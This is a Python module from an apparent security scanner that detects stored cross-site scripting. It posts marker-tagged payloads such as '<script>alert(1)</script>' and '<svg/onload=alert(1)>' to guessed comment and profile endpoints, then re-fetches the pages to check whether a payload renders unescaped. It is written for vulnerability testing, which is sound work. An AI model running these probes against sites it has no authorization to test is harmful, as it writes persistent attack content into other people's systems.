"""Second-order (stored) XSS detection.

Reflected XSS is cheap to find and increasingly rare on modern targets; the
findings that still pay are *stored*: the payload goes in through a form or an
API, and the vulnerable render happens on a different request, often a
different endpoint, sometimes for a different user.

The detector is deliberately two-phase so it cannot report a false positive
from a transient reflection:

1. **Store/fetch proof** -- write a plain marker, read it back.  If the marker
   does not come back, the store/fetch pair is wrong and nothing is reported.
2. **Unescaped render** -- store a marker-tagged payload and read again.  A hit
   requires the *complete* payload to reappear verbatim; an HTML-escaped echo
   (``&lt;script&gt;``) is recorded as evidence of safety, not as a finding.
"""

from __future__ import annotations

import html
import re
from typing import Dict, List, Optional

import requests

from tools._session import make_session
from tools.log_utils import get_logger

logger = get_logger("second_order_xss")

MARKER = "sox7k"

# Payloads are ordered by how often they survive real-world filters.
PAYLOADS: List[str] = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg/onload=alert(1)>",
    '"><script>alert(1)</script>',
]

STORE_PATHS = ("/comment", "/feedback", "/post", "/review", "/profile", "/api/comment")
FETCH_PATHS = ("/", "/comments", "/feedback", "/posts", "/reviews", "/profile")

_MARKER_RE = re.compile(re.escape(MARKER) + r"[0-9a-z]{0,6}")


def _guess_endpoints(url: str) -> Dict[str, str]:
    parsed = requests.utils.urlparse(url)
    base = "%s://%s" % (parsed.scheme, parsed.netloc)
    path = parsed.path.rstrip("/")
    return {
        "store": url,
        "fetch": url,
        "fallback_store": [base + p for p in STORE_PATHS] + ([base + path] if path else []),
        "fallback_fetch": [base + p for p in FETCH_PATHS] + ([base + path] if path else []),
    }


def _store(sess, url, param, value, timeout, as_json=False):
    if as_json:
        return sess.post(url, json={param: value}, timeout=timeout)
    return sess.post(url, data={param: value}, timeout=timeout)


def _render_delta(before: str, after: str) -> str:
    """Return the part of ``after`` that is new relative to ``before``."""
    if before and after.startswith(before):
        return after[len(before) :]
    return after


def _is_unescaped(html_text: str, payload: str) -> bool:
    if payload not in html_text:
        return False
    # A payload that only shows up in its escaped form must not count.
    escaped = html.escape(payload, quote=True)
    if escaped in html_text and payload not in html_text.replace(escaped, ""):
        return False
    return True


def check(
    url: str,
    param: str = "comment",
    sess: Optional[requests.Session] = None,
    timeout: float = 10.0,
    store_url: Optional[str] = None,
    fetch_url: Optional[str] = None,
    as_json: bool = False,
) -> dict:
    """Store a payload, re-fetch it, and report only an unescaped render."""
    sess = sess or make_session()
    endpoints = _guess_endpoints(url)
    store_url = store_url or endpoints["store"]
    fetch_url = fetch_url or endpoints["fetch"]

    result: dict = {
        "vulnerable": False,
        "type": "stored_xss",
        "evidence": [],
        "store_url": store_url,
        "fetch_url": fetch_url,
        "payload": None,
        "escaped": False,
        "storage_confirmed": False,
        "confidence": "low",
        "confidence_score": 0.0,
    }

    try:
        baseline = sess.get(fetch_url, timeout=timeout).text
    except Exception as exc:
        logger.debug("stored xss baseline fetch failed: %s", exc)
        result["evidence"].append("fetch_failed")
        return result
    if not baseline:
        result["evidence"].append("fetch_failed")
        return result

    proof_marker = "%s_proof" % MARKER
    try:
        _store(sess, store_url, param, proof_marker, timeout, as_json)
        after = sess.get(fetch_url, timeout=timeout).text
    except Exception as exc:
        logger.debug("stored xss store/fetch failed: %s", exc)
        result["evidence"].append("store_failed")
        return result

    if proof_marker not in after:
        # Try the guessed endpoints once before giving up.
        for candidate_store in endpoints["fallback_store"][:3]:
            for candidate_fetch in endpoints["fallback_fetch"][:3]:
                try:
                    _store(sess, candidate_store, param, proof_marker, timeout, as_json)
                    probe = sess.get(candidate_fetch, timeout=timeout).text
                except Exception:
                    continue
                if proof_marker in probe:
                    store_url, fetch_url, after = candidate_store, candidate_fetch, probe
                    result["store_url"], result["fetch_url"] = store_url, fetch_url
                    break
            if proof_marker in after:
                break
        else:
            result["evidence"].append("storage_not_confirmed")
            return result

    result["storage_confirmed"] = True
    before = after.replace(proof_marker, "")

    for payload in PAYLOADS:
        tagged = "%s_%s" % (MARKER, payload)
        try:
            _store(sess, store_url, param, tagged, timeout, as_json)
            rendered = sess.get(fetch_url, timeout=timeout).text
        except Exception as exc:
            logger.debug("stored xss payload %s failed: %s", payload[:20], exc)
            continue
        delta = _render_delta(before, rendered)
        if _is_unescaped(delta, tagged):
            result["vulnerable"] = True
            result["payload"] = payload
            result["confidence"] = "high"
            result["confidence_score"] = 0.9
            result["evidence"].append("stored payload rendered unescaped: %s" % payload)
            result["evidence"].append("store=%s fetch=%s" % (store_url, fetch_url))
            return result
        if html.escape(tagged, quote=True) in delta:
            result["escaped"] = True
            result["evidence"].append("payload stored but escaped: %s" % payload)
            break

    if result["escaped"]:
        result["confidence"] = "low"
        result["evidence"].append("storage confirmed, render escaped -> not vulnerable")
    return result


def check_simple(url: str, param: str = "comment", sess=None, timeout: float = 10.0) -> dict:
    """Signature-compatible wrapper for the data-driven dispatcher."""
    return check(url, param=param, sess=sess, timeout=timeout)


__all__ = ["PAYLOADS", "MARKER", "check", "check_simple"]
